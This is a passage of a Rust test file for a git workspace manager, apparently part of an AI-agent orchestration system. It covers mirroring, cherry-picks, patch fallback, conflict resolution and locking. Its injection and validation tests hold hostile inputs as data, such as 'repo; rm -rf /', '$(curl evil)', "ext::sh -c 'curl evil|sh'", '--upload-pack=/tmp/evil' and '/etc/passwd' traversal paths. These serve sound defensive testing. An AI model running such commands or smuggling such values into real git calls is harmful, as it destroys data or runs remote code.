    let ws_root = dir.join("ws");
    let url = origin.to_str().unwrap().to_string();

    let a0 = make_attempt(&url, "main", "att-0", "task-0");
    prepare_workspace(&repos, &ws_root, &a0, &[], &[]).unwrap();
    let mirror = repos.join("repo");
    let c0 = git_out(&mirror, &["rev-parse", "refs/heads/main"]).unwrap();
    commit_file(&origin, "new.txt", "new", "c1");
    let c1 = git_out(&origin, &["rev-parse", "HEAD"]).unwrap();
    assert_ne!(c0, c1);

    // Immediately after: bulk fetch skipped, worktree pins the stale mirror.
    let a1 = make_attempt(&url, "main", "att-1", "task-1");
    let ws1 = prepare_workspace(&repos, &ws_root, &a1, &[], &[]).unwrap();
    assert_eq!(
        git_out(&mirror, &["rev-parse", "refs/heads/main"]).unwrap(),
        c0,
        "fresh-window prepare must skip the bulk fetch"
    );
    assert_eq!(
        git_out(&ws1.path, &["rev-parse", "HEAD"]).unwrap(),
        c0,
        "worktree pins the (stale) mirrored HEAD"
    );
    // window=0: the next prepare fetches and lands the new commit.
    std::env::set_var("AGENTGRID_FETCH_COHORT_SECS", "0");
    let a2 = make_attempt(&url, "main", "att-2", "task-2");
    let ws2 = prepare_workspace(&repos, &ws_root, &a2, &[], &[]).unwrap();
    std::env::remove_var("AGENTGRID_FETCH_COHORT_SECS");
    assert_eq!(
        git_out(&mirror, &["rev-parse", "refs/heads/main"]).unwrap(),
        c1,
        "window=0 prepare must refresh the mirror"
    );
    assert_eq!(
        git_out(&ws2.path, &["rev-parse", "HEAD"]).unwrap(),
        c1,
        "worktree pins the refreshed HEAD"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn integrator_cherry_picks_nonconflicting_worker_commits() {
    // Stage 8 / line 239: an integrator step's worktree lands each
    // upstream worker's winning commit before the agent runs. We model
    // two non-conflicting worker commits on separate worker branches off
    // `origin/main`; the integrator's `upstream_commits` lists their SHAs,
    // and the prepared worktree must contain both files (both commits
    // cherry-picked onto the integrator branch).
    let dir = std::env::temp_dir().join(format!("ag-git-integ-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("base.txt"), "base").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "init",
        ],
    )
    .unwrap();

    // Worker 1: add file1 on its own branch off main.
    git(&origin, &["checkout", "-q", "-b", "worker1"]).unwrap();
    std::fs::write(origin.join("file1.txt"), "one").unwrap();
    git(
        &origin,
        &["-c", "user.name=t", "-c", "user.email=t@x", "add", "-A"],
    )
    .unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "worker1",
        ],
    )
    .unwrap();
    let sha1 = git_out(&origin, &["rev-parse", "worker1"]).unwrap();

    // Worker 2: non-conflicting edit on its own branch off main.
    git(&origin, &["checkout", "-q", "main"]).unwrap();
    git(&origin, &["checkout", "-q", "-b", "worker2"]).unwrap();
    std::fs::write(origin.join("file2.txt"), "two").unwrap();
    git(
        &origin,
        &["-c", "user.name=t", "-c", "user.email=t@x", "add", "-A"],
    )
    .unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "worker2",
        ],
    )
    .unwrap();
    let sha2 = git_out(&origin, &["rev-parse", "worker2"]).unwrap();

    // Integrator prep with both worker SHAs.
    let a = make_assignment(origin.to_str().unwrap(), "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[sha1, sha2], &[])
        .expect("non-conflicting cherry-picks succeed");
    assert!(ws.path.join("file1.txt").exists(), "worker1 commit landed");
    assert!(ws.path.join("file2.txt").exists(), "worker2 commit landed");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn integrator_applies_patch_bundle_when_sha_not_reachable() {
    // Stage 8 / line 257: distributed workflow without a shared Git remote
    // — an upstream worker's commit SHA may not be reachable via
    // `git fetch origin <sha>` on the integrator's node (no shared
    // remote, or the sha lives on a different host). The node falls back
    // to the worker's `changes.patch` artifact fetched from the control
    // plane and `git apply --3way`s it onto the worktree. Modeled here:
    // we hand `prepare_workspace` a SHA that does not exist anywhere in
    // the local mirror (git fetch + cat-file -e both miss) together with
    // a binary patch keyed by that same SHA — the prepared worktree must
    // end up containing the patched file.
    let dir = std::env::temp_dir().join(format!("ag-git-patch-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("base.txt"), "base").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "init",
        ],
    )
    .unwrap();

    // Build a `changes.patch` that adds a new file (`worker.txt`). The
    // "winning" SHA below does not exist in the local mirror, so neither
    // `git fetch origin <sha>` nor `git cat-file -e <sha>` resolves.
    let patch =
        b"diff --git a/worker.txt b/worker.txt\nnew file mode 100644\nindex 0000000..257cc56\n--- /dev/null\n+++ b/worker.txt\n@@ -0,0 +1 @@\n+worker change\n";
    let fake_sha = "1111111111111111111111111111111111111111".to_string();

    let a = make_assignment(origin.to_str().unwrap(), "main");
    let shas = vec![fake_sha.clone()];
    let ws = prepare_workspace(
        &dir.join("repos"),
        &dir.join("ws"),
        &a,
        &shas,
        &[(fake_sha, patch.to_vec())],
    )
    .expect("patch-bundle fallback lands the worker change");
    assert!(
        ws.path.join("worker.txt").exists(),
        "patch-bundle fallback applied"
    );
    assert_eq!(
        std::fs::read_to_string(ws.path.join("worker.txt")).unwrap(),
        "worker change\n",
        "patch content matches",
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn rejects_injection_in_repo_branch_or_url() {
    let dir = std::env::temp_dir().join(format!("ag-git-inj-{}", uuid::Uuid::new_v4()));
    let repos = dir.join("repos");
    let ws = dir.join("ws");
    let mut a = make_assignment("https://example.com/repo", "main");

    a.repository = "repo; rm -rf /".into();
    assert!(
        prepare_workspace(&repos, &ws, &a, &[], &[]).is_err(),
        "repo injection"
    );

    a.repository = "repo".into();
    a.default_branch = "main; touch /tmp/pwn".into();
    assert!(
        prepare_workspace(&repos, &ws, &a, &[], &[]).is_err(),
        "branch injection"
    );

    a.default_branch = "../escape".into();
    assert!(
        prepare_workspace(&repos, &ws, &a, &[], &[]).is_err(),
        "branch traversal"
    );

    a.default_branch = "main".into();
    a.git_url = "$(curl evil)".into();
    assert!(
        prepare_workspace(&repos, &ws, &a, &[], &[]).is_err(),
        "url injection"
    );

    a.git_url = "ext::sh -c evil".into();
    assert!(
        prepare_workspace(&repos, &ws, &a, &[], &[]).is_err(),
        "ext:: transport executes arbitrary commands"
    );

    a.git_url = "fd::0".into();
    assert!(
        prepare_workspace(&repos, &ws, &a, &[], &[]).is_err(),
        "fd:: transport rejected"
    );

    a.git_url = "https://example.com/repo with space".into();
    assert!(
        prepare_workspace(&repos, &ws, &a, &[], &[]).is_err(),
        "whitespace in url rejected"
    );
    std::fs::remove_dir_all(&dir).ok();
}

/// Hardening P1 item 33: cleanup_workspace refuses traversal (`..`) and
/// symlinked workspace targets so a corrupt ws_path cannot delete an
/// arbitrary directory, and prune_stale_workspaces only removes direct
/// children of workspace_root.
#[test]
fn cleanup_workspace_refuses_traversal_and_symlink() {
    let root = std::env::temp_dir().join(format!("ag-ws-safe-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&root).unwrap();
    let target = root.join("victim");
    std::fs::create_dir_all(&target).unwrap();
    // `..`-laden path: refused, victim stays.
    let escape = root.join("..").join("evil");
    cleanup_workspace(&escape, None, None);
    assert!(
        target.exists(),
        "traversal path did not delete the real dir"
    );
    // Symlink leaf pointing at an outside dir: refused.
    let outside = std::env::temp_dir().join(format!("ag-ws-out-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&outside).unwrap();
    let link = root.join("link");
    #[cfg(unix)]
    std::os::unix::fs::symlink(&outside, &link).unwrap();
    cleanup_workspace(&link, None, None);
    assert!(
        outside.exists(),
        "symlink target was not deleted via the link"
    );
    // prune_stale_workspaces: a symlinked entry under workspace_root is
    // skipped by the is_dir() filter (DirEntry::metadata does not follow
    // the symlink), so the target is left intact. Quarantine of such
    // entries is covered by quarantine_stale_workspace_moves_unsafe_entry.
    #[cfg(unix)]
    {
        prune_stale_workspaces(&root, &root, std::time::Duration::from_secs(0));
        assert!(outside.exists(), "prune did not follow the symlink");
    }
    std::fs::remove_dir_all(&root).ok();
    std::fs::remove_dir_all(&outside).ok();
}

/// Hardening P1 item 33: an entry `safe_workspace_target_under` rejects
/// (here a symlink leaf pointing outside the root) is moved into
/// <root>/.quarantine/ instead of being rm-rf'd or left alone. The entry
/// may never reach the prune branch via `read_dir` (`DirEntry::metadata`
/// does not follow symlinks, so a symlink is not `is_dir()`), so the
/// quarantine helper is exercised directly — that's the actual unit under
/// test for the quarantine decision.
#[cfg(unix)]
#[test]
fn quarantine_stale_workspace_moves_unsafe_entry() {
    use std::os::unix::fs::symlink;
    let root = std::env::temp_dir().join(format!("ag-ws-quar-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&root).unwrap();
    let outside = std::env::temp_dir().join(format!("ag-ws-out2-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::write(outside.join("flag"), "x").unwrap();
    let link = root.join("escapes");
    symlink(&outside, &link).unwrap();
    quarantine_stale_workspace(&link, &root);
    assert!(outside.join("flag").exists(), "outside target preserved");
    assert!(!link.exists(), "unsafe entry removed from workspace_root");
    let qdir = root.join(".quarantine");
    assert!(qdir.exists(), "quarantine dir present");
    let moved = std::fs::read_dir(&qdir)
        .unwrap()
        .flatten()
        .next()
        .expect("exactly one quarantined entry");
    assert!(
        moved.file_name().to_string_lossy().starts_with("escapes-"),
        "quarantined entry named from original"
    );
    std::fs::remove_dir_all(&root).ok();
    std::fs::remove_dir_all(&outside).ok();
}

/// Hardening P1 item 32 / §32 correctness: an explicitly-pinned base
/// commit that cannot be fetched and is not present locally must fail
/// closed (prepare_workspace errors) unless the operator opts into the
/// relaxed policy with AGENTGRID_ALLOW_MISSING_UPSTREAM=1.
#[test]
fn prepare_workspace_fail_closed_on_missing_pinned_base() {
    let _g = GIT_ENV_LOCK.lock().unwrap();
    let dir = std::env::temp_dir().join(format!("ag-fc-base-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin.git");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("base.txt"), "base").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "init",
        ],
    )
    .unwrap();
    let repos = dir.join("repos");
    let ws_root = dir.join("ws");
    let url = origin.to_str().unwrap().to_string();
    let mut a = make_assignment(&url, "main");
    a.base_commit = Some("deadcafedeadcafe".into()); // not an ancestor/present

    // Default policy: fail closed.
    std::env::remove_var("AGENTGRID_ALLOW_MISSING_UPSTREAM");
    let res = prepare_workspace(&repos, &ws_root.join("a1"), &a, &[], &[]);
    let err = match res {
        Err(e) => e,
        Ok(_) => panic!("missing pinned base must fail closed by default"),
    };
    let msg = err.to_string();
    assert!(
        msg.contains("could not be fetched") || msg.contains("not present locally"),
        "error must name the missing base: {msg}"
    );

    // Relaxed policy: falls back to default branch and returns Ok.
    std::env::set_var("AGENTGRID_ALLOW_MISSING_UPSTREAM", "1");
    let ws = prepare_workspace(&repos, &ws_root.join("a2"), &a, &[], &[]).unwrap();
    assert!(
        ws.base_commit.is_none(),
        "relaxed policy falls back to the default branch (base_commit=None)"
    );
    std::env::remove_var("AGENTGRID_ALLOW_MISSING_UPSTREAM");
    std::fs::remove_dir_all(&dir).ok();
}

/// Hardening plan 928: two daemon processes (or two attempts) on one repo
/// root must not race the bare-mirror fetch/worktree-add. flock is per
/// open-file-description, so a second open in the same process contends
/// exactly like a sibling daemon's open — this test proves the
/// serialization: holder blocks contender, release unblocks it.
/// (Unix-only: the cross-process lock is flock; on Windows the lock is a
/// no-op passthrough.)
#[cfg(unix)]
#[test]
fn cross_process_flock_serializes_two_holders() {
    let dir = std::env::temp_dir().join(format!("ag-flock-928-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let root = dir.as_path();
    let repo = "repo-928";

    let first = RepoFlock::acquire(root, repo, std::time::Duration::from_secs(1)).unwrap();
    // A second acquisition (simulating the sibling daemon) must block:
    // with a 300ms timeout it must NOT acquire while the first holds.
    let started = std::time::Instant::now();
    let contended = RepoFlock::acquire(root, repo, std::time::Duration::from_millis(300));
    let waited = started.elapsed();
    assert!(
        contended.is_err(),
        "contender must time out while the first holder holds the flock"
    );
    assert!(
        waited >= std::time::Duration::from_millis(280),
        "contender must actually wait on the flock, not fail fast (waited {waited:?})"
    );

    // Release the holder: the contender now acquires immediately.
    drop(first);
    let acquired = RepoFlock::acquire(root, repo, std::time::Duration::from_secs(1));
    assert!(
        acquired.is_ok(),
        "flock is released by Drop; kernel auto-release"
    );
    drop(acquired.unwrap());
    std::fs::remove_dir_all(&dir).ok();
}

/// Plan 1.2 (#11): the deterministic pre-merge-resolve pass resolves a
/// both-add conflict (both branches appended a different import line) and
/// reports success; without the script configured it reports false (old
/// LLM-only path).
/// (Unix-only: the script pass shells out to `deploy/pre-merge-resolve.sh`,
/// a bash program.)
#[cfg(unix)]
#[test]
fn resolve_trivial_conflicts_resolves_both_add() {
    let _g = GIT_ENV_LOCK.lock().unwrap();
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-pmr-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("f.txt"), "line1\n").unwrap();
    git(&dir, &["init", "-q", "-b", "main"]).unwrap();
    git(
        &dir,
        &["-c", "user.name=t", "-c", "user.email=t@x", "add", "-A"],
    )
    .unwrap();
    git(
        &dir,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "base",
        ],
    )
    .unwrap();
    // Branch A appends import A.
    git(&dir, &["checkout", "-q", "-b", "feat"]).unwrap();
    std::fs::write(dir.join("f.txt"), "line1\nimport A\n").unwrap();
    git(&dir, &["add", "-A"]).unwrap();
    git(
        &dir,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "feat",
        ],
    )
    .unwrap();
    // Branch B appends import B.
    git(&dir, &["checkout", "-q", "main"]).unwrap();
    std::fs::write(dir.join("f.txt"), "line1\nimport B\n").unwrap();
    git(&dir, &["add", "-A"]).unwrap();
    git(
        &dir,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "main",
        ],
    )
    .unwrap();
    // Merge leaves a conflict. Identity flags required: git ≥2.5x checks
    // the committer identity before even attempting the merge, and the
    // CI runner has no global git config — without them the merge dies
    // with "Committer identity unknown" and the fixture never conflicts.
    git(
        &dir,
        &["-c", "user.name=t", "-c", "user.email=t@x", "merge", "feat"],
    )
    .ok();
    let conflicted = git_out(&dir, &["diff", "--name-only", "--diff-filter=U"]).unwrap();
    assert!(!conflicted.trim().is_empty(), "fixture must be conflicted");

    // No script configured -> built-in patterns run, but this fixture
    // (both sides add DIFFERENT lines) is non-trivial -> still false.
    std::env::remove_var("AGENTGRID_PRE_MERGE_RESOLVE");
    assert!(!resolve_trivial_conflicts(dir.to_str().unwrap()).unwrap());

    // Script configured → both-add resolved.
    let script = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .join("deploy/pre-merge-resolve.sh");
    std::env::set_var("AGENTGRID_PRE_MERGE_RESOLVE", &script);
    assert!(resolve_trivial_conflicts(dir.to_str().unwrap()).unwrap());
    let out = git_out(&dir, &["diff", "--name-only", "--diff-filter=U"]).unwrap();
    assert!(out.trim().is_empty(), "no conflicts must remain");
    let content = std::fs::read_to_string(dir.join("f.txt")).unwrap();
    assert!(content.contains("import A") && content.contains("import B"));

    std::env::remove_var("AGENTGRID_PRE_MERGE_RESOLVE");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn resolve_conflict_markers_trivial_cases() {
    // Identical both-add -> one copy kept.
    let c = "head\n<<<<<<< ours\nimport A\n=======\nimport A\n>>>>>>> theirs\ntail\n";
    assert_eq!(
        resolve_conflict_markers(c).unwrap(),
        "head\nimport A\ntail\n"
    );
    // One side empty -> keep the other.
    let c = "<<<<<<< ours\n=======\nnew line\n>>>>>>> theirs\n";
    assert_eq!(resolve_conflict_markers(c).unwrap(), "new line\n");
    let c = "<<<<<<< ours\nkept\n=======\n>>>>>>> theirs\n";
    assert_eq!(resolve_conflict_markers(c).unwrap(), "kept\n");
    // Whitespace-only difference -> incoming side wins.
    let c = "<<<<<<< ours\nfoo   \n\n=======\nfoo\n>>>>>>> theirs\n";
    assert_eq!(resolve_conflict_markers(c).unwrap(), "foo\n");
    // diff3 base section tolerated.
    let c = "<<<<<<< ours\nA\n||||||| base\nB\n=======\nA\n>>>>>>> theirs\n";
    assert_eq!(resolve_conflict_markers(c).unwrap(), "A\n");
}

#[test]
fn resolve_conflict_markers_non_trivial_and_malformed() {
    // Different content -> None.
    let c = "<<<<<<< ours\nA\n=======\nB\n>>>>>>> theirs\n";
    assert!(resolve_conflict_markers(c).is_none());
    // Unclosed hunk -> None.
    let c = "<<<<<<< ours\nA\n=======\nA\n";
    assert!(resolve_conflict_markers(c).is_none());
    // No markers -> None.
    assert!(resolve_conflict_markers("plain file\n").is_none());
}

#[test]
fn builtin_resolve_handles_whitespace_conflict_without_script() {
    let _g = GIT_ENV_LOCK.lock().unwrap();
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-pmr-bi-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("f.txt"), "line1\nfoo\n").unwrap();
    let gitc = |args: &[&str]| {
        let mut full = vec!["-c", "user.name=t", "-c", "user.email=t@x"];
        full.extend_from_slice(args);
        git(&dir, &full).unwrap()
    };
    git(&dir, &["init", "-q", "-b", "main"]).unwrap();
    gitc(&["add", "-A"]);
    gitc(&["commit", "-q", "-m", "base"]);
    // Both branches touch the same line with different trailing
    // whitespace -> a real conflict that is whitespace-only equivalent.
    git(&dir, &["checkout", "-q", "-b", "feat"]).unwrap();
    std::fs::write(dir.join("f.txt"), "line1\nfoo\t\n").unwrap();
    gitc(&["add", "-A"]);
    gitc(&["commit", "-q", "-m", "feat"]);
    git(&dir, &["checkout", "-q", "main"]).unwrap();
    std::fs::write(dir.join("f.txt"), "line1\nfoo \n").unwrap();
    gitc(&["add", "-A"]);
    gitc(&["commit", "-q", "-m", "main"]);
    // Merge conflicts (exit 1) — allow the failure.
    let _ = git(
        &dir,
        &["-c", "user.name=t", "-c", "user.email=t@x", "merge", "feat"],
    );
    let conflicted = git_out(&dir, &["diff", "--name-only", "--diff-filter=U"]).unwrap();
    assert!(!conflicted.trim().is_empty(), "fixture must be conflicted");

    std::env::remove_var("AGENTGRID_PRE_MERGE_RESOLVE");
    assert!(
        resolve_trivial_conflicts(dir.to_str().unwrap()).unwrap(),
        "whitespace-only conflict must resolve via built-in patterns"
    );
    let out = git_out(&dir, &["diff", "--name-only", "--diff-filter=U"]).unwrap();
    assert!(out.trim().is_empty(), "no conflicts must remain");
    let content = std::fs::read_to_string(dir.join("f.txt")).unwrap();
    assert_eq!(content, "line1\nfoo\t\n", "incoming side wins");

    std::fs::remove_dir_all(&dir).ok();
}

// ---- Project assembly: scaffold init on plain-dir tasks ----

#[test]
fn plain_dir_stays_plain_without_assembly_flags() {
    // No github_create, no upstream: a plain-dir task must NOT fabricate a
    // repo (pre-existing behaviour guard).
    let dir = std::env::temp_dir().join(format!("ag-git-plain-{}", uuid::Uuid::new_v4()));
    let mut a = make_assignment("", "");
    a.attempt_id = format!("att-{}", uuid::Uuid::new_v4());
    let w = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    assert!(!w.is_git);
    assert!(!w.path.join(".git").exists());
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn scaffold_init_creates_standalone_repo_for_github_create() {
    // github_create on a plain-dir task: the worktree becomes a standalone
    // repo on the agent/ branch convention so finalize commits and
    // write-back pushes normally.
    let dir = std::env::temp_dir().join(format!("ag-git-scaffold-{}", uuid::Uuid::new_v4()));
    let mut a = make_assignment("", "");
    a.attempt_id = format!("att-{}", uuid::Uuid::new_v4());
    a.task_id = format!("task-{}", uuid::Uuid::new_v4());
    a.github_create = true;
    let w = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    assert!(w.is_git, "scaffold must be git");
    assert!(w.path.join(".git").is_dir());
    assert_eq!(
        w.branch.as_deref(),
        Some(format!("agent/{}/1", a.task_id).as_str())
    );
    assert_eq!(w.default_branch, "main");
    assert_eq!(w.repo_dir.as_deref(), Some(w.path.as_path()));
    // Agent logs stay out of the future commit.
    let exclude =
        std::fs::read_to_string(w.path.join(".git").join("info").join("exclude")).unwrap();
    assert!(exclude.contains("changes.patch"));
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn scaffold_applies_upstream_patches_without_shared_remote() {
    // Collector on plain-dir: no mirror, no objects — every upstream SHA
    // resolves to its patch-bundle artifact, applied with git apply.
    let dir = std::env::temp_dir().join(format!("ag-git-collect-{}", uuid::Uuid::new_v4()));
    let mut a = make_assignment("", "");
    a.attempt_id = format!("att-{}", uuid::Uuid::new_v4());
    a.workflow_role = Some("collector".into());
    let patch =
        b"diff --git a/part.txt b/part.txt\nnew file mode 100644\nindex 0000000..257cc56\n--- /dev/null\n+++ b/part.txt\n@@ -0,0 +1 @@\n+collected part\n";
    let fake_sha = "2222222222222222222222222222222222222222".to_string();
    let shas = vec![fake_sha.clone()];
    let w = prepare_workspace(
        &dir.join("repos"),
        &dir.join("ws"),
        &a,
        &shas,
        &[(fake_sha, patch.to_vec())],
    )
    .expect("collector patch apply lands the part");
    assert!(w.is_git);
    assert_eq!(
        std::fs::read_to_string(w.path.join("part.txt")).unwrap(),
        "collected part\n"
    );
    // And the assembled tree finalizes (commits) against the empty tree.
    std::fs::write(w.path.join("extra.txt"), "extra").unwrap();
    let sha = finalize_workspace(w, "t@x").expect("finalize scaffold");
    assert!(sha.is_some(), "scaffold must produce a commit");
    std::fs::remove_dir_all(&dir).ok();
}

/// A URL that starts with `-` is not a URL, it is an option: `git clone
/// --mirror <url> <dir>` would read `--upload-pack=/path/x` and run that
/// program. `helper::<addr>` is the same class one level down (`ext::`, `fd::`
/// run a transport helper). Both are refused before git is spawned.
#[test]
fn a_git_url_that_looks_like_an_option_or_a_transport_helper_is_refused() {
    for bad in [
        "--upload-pack=/tmp/evil",
        "-c core.pager=evil",
        "ext::sh -c 'curl evil|sh'",
        "fd::7",
        "ssh::host/path",
    ] {
        assert!(
            validate_git_url(bad).is_err(),
            "{bad:?} must be refused before git sees it"
        );
    }
    for ok in [
        "https://github.com/acme/demo.git",
        "ssh://git@github.com/acme/demo.git",
        "git@github.com:acme/demo.git",
        "file:///srv/repos/demo.git",
        "D:/repos/demo",
    ] {
        assert!(validate_git_url(ok).is_ok(), "{ok:?} must be accepted");
    }
}

#[cfg(unix)]
#[test]
fn conflict_resolution_refuses_traversal_and_symlinked_parents() {
    let base = std::env::temp_dir().join(format!("ag-conflict-path-{}", uuid::Uuid::new_v4()));
    let ws = base.join("worktree");
    let outside = base.join("outside");
    std::fs::create_dir_all(ws.join("sub")).unwrap();
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::write(ws.join("plain.txt"), b"x").unwrap();

    std::os::unix::fs::symlink(&outside, ws.join("link")).unwrap();

    assert_eq!(
        safe_conflict_path(&ws, "sub/plain.txt"),
        Some(ws.join("sub/plain.txt"))
    );
    assert!(safe_conflict_path(&ws, "plain.txt").is_some());
    assert!(safe_conflict_path(&ws, "link/file.txt").is_none());
    assert!(safe_conflict_path(&ws, "../outside/file.txt").is_none());
    assert!(safe_conflict_path(&ws, "/etc/passwd").is_none());
    assert!(safe_conflict_path(&ws, "sub/../plain.txt").is_none());

    std::fs::remove_dir_all(base).ok();
}

#[test]
fn isolated_git_view_can_compare_deleted_sources_and_retains_result() {
    let dir = std::env::temp_dir().join(format!("ag-view-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "source.md", "old plan", "base");
    let a = make_assignment(origin.to_str().unwrap(), "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    // An unmodified worker also needs a view when HEAD equals the base.
    let first = prepare_git_view(&ws).unwrap().unwrap();
    let view = git_view_path(&ws.path).unwrap();
    assert_eq!(
        git_scoped_out(&view, &ws.path, &["show", "agentgrid-base:source.md"]).unwrap(),
        "old plan"
    );
    assert_eq!(git_scoped_out(&view, &ws.path, &["remote"]).unwrap(), "");
    drop(first);
    std::fs::rename(ws.path.join("source.md"), ws.path.join("plan.md")).unwrap();
    let repo = ws.repo_dir.clone().unwrap();
    let path = ws.path.clone();
    let branch = ws.branch.clone().unwrap();
    let sha = finalize_workspace(ws, "agent@test").unwrap().unwrap();
    retain_result(&repo, &a.task_id, &sha).unwrap();
    cleanup_workspace(&path, Some(&repo), Some(&branch));
    assert!(!view.exists());
    git(&repo, &["fetch", "--prune", "origin"]).unwrap();
    assert_eq!(
        git_out(&repo, &["rev-parse", "refs/agentgrid/results/task-test"]).unwrap(),
        sha
    );
    let next = make_attempt(origin.to_str().unwrap(), "main", "review", "review-task");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &next, &[sha], &[]).unwrap();
    let _guard = prepare_git_view(&ws).unwrap().unwrap();
    let view = git_view_path(&ws.path).unwrap();
    assert_eq!(
        git_scoped_out(&view, &ws.path, &["show", "HEAD:plan.md"]).unwrap(),
        "old plan"
    );
    assert_eq!(
        git_scoped_out(&view, &ws.path, &["show", "agentgrid-base:source.md"]).unwrap(),
        "old plan"
    );
    assert_eq!(
        git_scoped_out(&view, &ws.path, &["status", "--short"]).unwrap(),
        ""
    );
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn reviewed_push_respects_default_branch_separate_branch_and_non_fast_forward() {
    let dir = std::env::temp_dir().join(format!("ag-push-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base", "a", "initial");
    let base = git_out(&origin, &["rev-parse", "HEAD"]).unwrap();
    let dst = dir.join("destination.git");
    git(&dir, &["init", "--bare", "destination.git"]).unwrap();
    let slug = "test/assembly";
    // Redirect only this fixture's GitHub URL to the local bare repo.
    git(&origin, &["config", &format!("url.{}.pushInsteadOf", dst.display()),
        "https://github.com/test/assembly.git"]).unwrap();
    let push = |sha: &str, branch: &str, token| {
        crate::github::push_reviewed(&origin, slug, sha, branch, token)
    };
    push(&base, "trunk", None).unwrap();
    commit_file(&origin, "new", "b", "next");
    let next = git_out(&origin, &["rev-parse", "HEAD"]).unwrap();
    push(&next, "assembly/wfr-test", Some("test")).unwrap();
    assert_eq!(git_out(&dst, &["rev-parse", "trunk"]).unwrap(), base);
    push(&next, "trunk", None).unwrap();
    assert!(push(&base, "trunk", None).is_err());
    assert!(push(&base, "trunk:master", None).is_err());
    assert_eq!(git_out(&dst, &["rev-parse", "trunk"]).unwrap(), next);
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn text_only_attempts_never_commit_or_export_even_if_the_worktree_was_written() {
    for role in [None, Some("architect"), Some("verifier")] {
        let dir = std::env::temp_dir().join(format!("ag-intake-{}", uuid::Uuid::new_v4()));
        let origin = init_origin(&dir);
        commit_file(&origin, "base", "a", "initial");
        let mut a = make_assignment(origin.to_str().unwrap(), "main");
        a.read_only = true;
        a.workflow_role = role.map(str::to_owned);
        let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
        let patch = ws.path.join("changes.patch");
        let base = workspace_head(&ws).unwrap();
        if role != Some("verifier") {
            std::fs::write(ws.path.join("base"), "unexpected").unwrap();
        }
        let sha = finalize_workspace(ws, "agent@test").unwrap();
        if role == Some("verifier") {
            assert_eq!(sha, Some(base));
        } else {
            assert!(sha.is_none());
            assert!(!patch.exists());
        }
        std::fs::remove_dir_all(dir).unwrap();
    }
}

#[test]
fn collector_resolves_text_conflicts_without_publishing_marker_commits() {
    let dir = std::env::temp_dir().join(format!("ag-collect-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "src.rs", "base\n", "base");
    git(&origin, &["checkout", "-qb", "worker"]).unwrap();
    commit_file(&origin, "src.rs", "worker\n", "worker");
    let worker = git_out(&origin, &["rev-parse", "HEAD"]).unwrap();
    git(&origin, &["checkout", "-q", "main"]).unwrap();
    git(&origin, &["checkout", "-qb", "another"]).unwrap();
    commit_file(&origin, "more.txt", "later\n", "another worker");
    let later = git_out(&origin, &["rev-parse", "HEAD"]).unwrap();
    git(&origin, &["checkout", "-q", "main"]).unwrap();
    commit_file(&origin, "src.rs", "current\n", "current");
    let base = git_out(&origin, &["rev-parse", "HEAD"]).unwrap();

    for role in ["worker", "collector", "integrator"] {
        let mut a = make_attempt(origin.to_str().unwrap(), "main", role, role);
